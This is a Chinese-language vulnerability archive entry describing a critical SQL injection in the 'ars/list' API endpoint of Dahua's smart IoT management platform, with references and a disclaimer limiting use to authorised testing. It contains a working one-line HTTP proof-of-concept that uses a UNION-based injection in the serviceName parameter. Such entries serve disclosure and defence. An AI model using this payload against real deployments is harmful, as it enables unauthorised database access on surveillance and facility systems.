---
title: Dahua-智能物联综合管理平台 /evo-apigw/evo-arsm/1.0.0/ars/list SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 大华
product: Dahua
published: '2026-01-16'
poc: Public
language: http
source: https://gobysec.net/updates#Dahua
biupoc_url: https://poc.biu.life/ti/d-2CCsJJ668dbLYaQ4KHo-npxH2MNe3ZdauK8Ct7JPirUFbcHBDUxVJWCr9KNp5MQQUtmP3qZMWSu0vAGPSj67FZilAMFCTOleVJ_rw3OBtP8oeNAWGMyKqKjMGK4vyXD9oNXkf42YjKLyU4u_A
references:
- https://www.cnblogs.com/Domren/articles/19473055
- https://www.gm7.org/archives/30019
- https://cn-sec.com/archives/4900102.html
- https://security.zone.ci/secarticles/wx/485401.html
- https://it.idocdown.com/app/articles/blogs/detail/18175
- https://www.gm7.org/archives/32410
- https://cn-sec.com/archives/4897370.html
- https://www.gm7.org/archives/31107
- https://cn-sec.com/archives/4905563.html
- https://www.gm7.org/archives/59422
---

# Dahua-智能物联综合管理平台 /evo-apigw/evo-arsm/1.0.0/ars/list SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/d-2CCsJJ668dbLYaQ4KHo-npxH2MNe3ZdauK8Ct7JPirUFbcHBDUxVJWCr9KNp5MQQUtmP3qZMWSu0vAGPSj67FZilAMFCTOleVJ_rw3OBtP8oeNAWGMyKqKjMGK4vyXD9oNXkf42YjKLyU4u_A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：Dahua
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

大华智能物联综合管理平台是一款集成多项业务管理功能的智能物联基础软件，广泛应用于智能园区和商业综合体等场景。该系统的 /ars/list 接口存在SQL注入漏洞，攻击者可以通过构造恶意请求执行任意SQL语句，可能导致敏感信息泄露或数据库被篡改。

## PoC

```http
GET /evo-apigw/evo-arsm/1.0.0/ars/list?serviceName=%27+UNION+ALL+SELECT+NULL,NULL,NULL,CONCAT(0x7e,(select%20md5(46911583)),0x7e),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--+- HTTP/1.1
```

独立文件：[`pocs/2026/2026_dahua-智能物联综合管理平台-evo-apigw-evo-arsm-1-0-0-ars-list-sql-注入漏洞.http`](../../pocs/2026/2026_dahua-智能物联综合管理平台-evo-apigw-evo-arsm-1-0-0-ars-list-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Dahua
- https://www.cnblogs.com/Domren/articles/19473055
- https://www.gm7.org/archives/30019
- https://cn-sec.com/archives/4900102.html
- https://security.zone.ci/secarticles/wx/485401.html
- https://it.idocdown.com/app/articles/blogs/detail/18175
- https://www.gm7.org/archives/32410
- https://cn-sec.com/archives/4897370.html
- https://www.gm7.org/archives/31107
- https://cn-sec.com/archives/4905563.html
- https://www.gm7.org/archives/59422
